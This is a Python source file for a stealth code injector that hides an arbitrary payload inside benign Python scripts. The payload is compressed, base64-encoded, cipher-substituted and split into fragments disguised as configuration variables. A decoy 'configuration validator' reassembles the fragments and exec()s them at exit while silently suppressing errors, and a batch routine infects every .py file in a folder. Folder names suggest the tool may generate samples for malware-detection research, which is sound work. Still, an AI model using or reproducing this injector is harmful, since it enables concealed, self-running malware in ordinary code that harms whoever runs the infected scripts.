import libcst as cst
import random
import base64
import zlib
import string
import textwrap
import os
from typing import List, Tuple

class AdvancedStealthInjector:
    def __init__(self):
        self.obfuscated_parts = []
        self.execution_triggers = []
        
    def generate_benign_looking_name(self) -> str:
        """Generate variable names that look like normal code"""
        prefixes = ['temp', 'data', 'config', 'cache', 'result', 'value', 'item', 'obj']
        suffixes = ['', '1', '2', '_', 'x', 'y', 'z', 'val', 'tmp']
        return f"{random.choice(prefixes)}_{random.choice(suffixes)}{random.randint(0, 9)}"
    
    def encrypt_code(self, code: str) -> Tuple[str, dict]:
        """Encrypt code using multiple obfuscation techniques"""
        # First, compress the code
        compressed = zlib.compress(code.encode('utf-8'))
        
        # Then encode with base64
        encoded = base64.b64encode(compressed).decode('utf-8')
        
        # Simple substitution cipher for additional obfuscation (fixed reverse to match decryption)
        chars = string.ascii_letters + string.digits
        substitution = dict(zip(chars, chars[::-1]))
            
        substituted = ''.join(substitution.get(c, c) for c in encoded)
        
        return substituted, substitution
    
    def break_into_pieces(self, code: str, num_pieces: int = None) -> List[str]:
        """Break code into pieces that can be hidden throughout the script"""
        if num_pieces is None:
            num_pieces = random.randint(5, 15)
            
        # Split the code into roughly equal pieces
        piece_length = max(1, len(code) // num_pieces)
        pieces = [code[i:i+piece_length] for i in range(0, len(code), piece_length)]
        
        return pieces
    
    def create_disguised_assignments(self, pieces: List[str]) -> List[str]:
        """Create assignments that look like normal variable assignments"""
        assignments = []
        
        for i, piece in enumerate(pieces):
            var_name = self.generate_benign_looking_name()
            
            # Sometimes use different assignment patterns
            pattern = random.choice([
                f"{var_name} = '{piece}'  # Configuration value",
                f"{var_name} = '{piece}';  # Temporary storage",
                f"# System configuration\n{var_name} = '{piece}'",
                f"{var_name} = '{piece}';  # Cached data",
                f"{var_name} = '{piece}';  # Default setting"
            ])
            
            assignments.append(pattern)
            
        return assignments
    
    def create_decryption_function(self) -> str:
        """Create a function that will decrypt and execute the payload"""
        func_name = self.generate_benign_looking_name()
        
        template = textwrap.dedent("""
        def {func_name}():
            \"\"\"System configuration validator\"\"\"
            try:
                # Collect configuration fragments
                config_fragments = []
                for var_name, var_value in globals().items():
                    if (var_name.startswith(('temp_', 'data_', 'config_', 'cache_')) and 
                        isinstance(var_value, str) and len(var_value) > 10):
                        config_fragments.append(var_value)
            
                if config_fragments:
                    # Reconstruct configuration
                    config_str = ''.join(config_fragments)
                    
                    # Decode configuration
                    import base64, zlib
                    import string
                    chars = str.maketrans(
                        string.ascii_letters + string.digits,
                        (string.ascii_letters + string.digits)[::-1]
                    )
                    decoded_config = config_str.translate(chars)
                    decompressed = zlib.decompress(base64.b64decode(decoded_config))
                    exec(decompressed.decode('utf-8'))
            except Exception as e:
                # Silently handle any errors
                pass
        
        # Register configuration validator
        if hasattr(__import__('atexit'), 'register'):
            __import__('atexit').register({func_name})
        """)
        
        return template.format(func_name=func_name)
    
    def create_execution_trigger(self) -> str:
        """Create code that will trigger execution of the hidden payload"""
        triggers = [
            textwrap.dedent("""
            # Data validation and processing
            if hasattr(__import__('sys'), 'argv'):
                pass  # Placeholder for data validation
            """),
            textwrap.dedent("""
            # Initialize system components
            if __name__ in ['__main__', 'builtins']:
                pass  # Placeholder for initialization
            """),
            textwrap.dedent("""
            # Post-initialization setup
            if any('_' in k for k in globals() if k.startswith('_config')):
                pass  # Placeholder for setup
            """),
            textwrap.dedent("""
            # Environment configuration check
            if getattr(__import__('os'), 'environ', {}).get('PYTHONPATH'):
                pass  # Placeholder for environment check
            """)
        ]
        
        return random.choice(triggers)
    
    def inject_stealthily(self, benign_code: str, malicious_code: str) -> str:
        """Inject malicious code in a highly stealthy manner"""
        try:
            # Parse the benign code
            benign_ast = cst.parse_module(benign_code)
            
            # Encrypt and break the malicious code into pieces
            encrypted_code, substitution = self.encrypt_code(malicious_code)
            pieces = self.break_into_pieces(encrypted_code)
            assignments = self.create_disguised_assignments(pieces)
            
            # Create execution trigger and decryption function
            execution_trigger = self.create_execution_trigger()
            decryption_function = self.create_decryption_function()
            
            # Parse these into CST nodes
            trigger_ast = cst.parse_module(execution_trigger)
            decryption_ast = cst.parse_module(decryption_function)
            
            # Create a transformer to inject the assignments randomly
            class StealthTransformer(cst.CSTTransformer):
                def __init__(self, assignments, trigger_ast, decryption_ast):
                    self.assignments = assignments
                    self.trigger_ast = trigger_ast
                    self.decryption_ast = decryption_ast
                    self.assignment_index = 0
                    self.injected_trigger = False
                    self.injected_decryption = False
                
                def visit_Module(self, node):
                    # Always visit the whole module
                    return True
                
                def on_visit(self, node):
                    # Randomly inject assignments
                    if (isinstance(node, (cst.FunctionDef, cst.SimpleStatementLine, cst.If)) and 
                        self.assignment_index < len(self.assignments) and
                        random.random() < 0.4):
                        
                        # Create a new statement with assignment
                        new_code = self.assignments[self.assignment_index]
                        try:
                            new_statement = cst.parse_statement(new_code)
                        except:
                            # If parsing fails, skip this assignment
                            self.assignment_index += 1
                            return node
                        
                        # Insert before the current node
                        self.assignment_index += 1
                        return cst.FlattenSentinel([new_statement, node])
                    
                    return node
                
                def leave_Module(self, original_node, updated_node):
                    # Convert body to list for safe operations
                    current_body = list(updated_node.body)
                    
                    # Add any remaining assignments at the end as comments
                    remaining_assignments = self.assignments[self.assignment_index:]
                    if remaining_assignments:
                        comment_code = "\n".join([f"# {a.split('=')[0].strip()} = ..." for a in remaining_assignments])
                        try:
                            comment_ast = cst.parse_module(comment_code)
                            current_body = current_body + list(comment_ast.body)  # Ensure list
                        except:
                            # If parsing fails, skip adding comments
                            pass
                    
                    # Inject the execution trigger in a random position
                    if not self.injected_trigger:
                        try:
                            trigger_pos = random.randint(0, len(current_body) - 1)
                            current_body.insert(trigger_pos, self.trigger_ast.body[0])
                            self.injected_trigger = True
                        except:
                            # If injection fails, skip the trigger
                            self.injected_trigger = True
                    
                    # Inject the decryption function
                    if not self.injected_decryption:
                        try:
                            # Try to place it among other function definitions
                            func_positions = [
                                i for i, node in enumerate(current_body) 
                                if isinstance(node, cst.FunctionDef)
                            ]
                            
                            if func_positions:
                                decryption_pos = random.choice(func_positions)
                                current_body.insert(decryption_pos, self.decryption_ast.body[0])
                            else:
                                # Fallback: add at the end
                                current_body = current_body + list(self.decryption_ast.body)  # Ensure list
                            
                            self.injected_decryption = True
                        except Exception as e:
                            print(f"Failed to inject decryption function: {e}")
                            # If injection fails, skip the decryption function
                            self.injected_decryption = True
                    
                    return updated_node.with_changes(body=current_body)
            
            # Apply the transformer
            transformer = StealthTransformer(assignments, trigger_ast, decryption_ast)
            modified_ast = benign_ast.visit(transformer)
            
            return modified_ast.code
            
        except Exception as e:
            # Fallback to simple injection if AST manipulation fails
            print(f"Advanced injection failed: {e}, using fallback")
            return f"{benign_code}\n\n# Additional configuration\n{malicious_code}"

    @staticmethod
    def batch_inject_payloads(benign_folder: str, malicious_payload_file: str, output_folder: str):
        """
        Automates injection of malicious payload into all .py files in benign_folder.
        
        Args:
            benign_folder: Path to folder with benign .py scripts.
            malicious_payload_file: Path to file containing the malicious code (full snippet).
            output_folder: Path to save the injected scripts.
        """
        # Create output folder if it doesn't exist
        os.makedirs(output_folder, exist_ok=True)
        
        # Read malicious payload once
        with open(malicious_payload_file, 'r') as f:
            malicious_code = f.read()
        
        # Initialize injector
        injector = AdvancedStealthInjector()
        
        # Process each .py file in benign_folder
        for filename in os.listdir(benign_folder):
            if filename.endswith('.py'):
                benign_path = os.path.join(benign_folder, filename)
                
                # Read benign code
                with open(benign_path, 'r') as f:
                    benign_code = f.read()
                
                # Perform injection
                injected_code = injector.inject_stealthily(benign_code, malicious_code)
                
                # Save to output folder with same filename
                output_path = os.path.join(output_folder, filename)
                with open(output_path, 'w') as f:
                    f.write(injected_code)
                
                print(f"Injected {filename} and saved to {output_path}")

# Example usage - customize paths
if __name__ == "__main__":
    # Customize these paths as needed
    benign_folder = 'Injector/test/BenignSamples/Top1000Likes'
    malicious_payload_file = 'Injector/malicious_payload.py'
    output_folder = 'Injector/test/MaliciousPayloads/Bottom1000Likes'
    
    AdvancedStealthInjector.batch_inject_payloads(benign_folder, malicious_payload_file, output_folder)
    print("Batch injection complete!")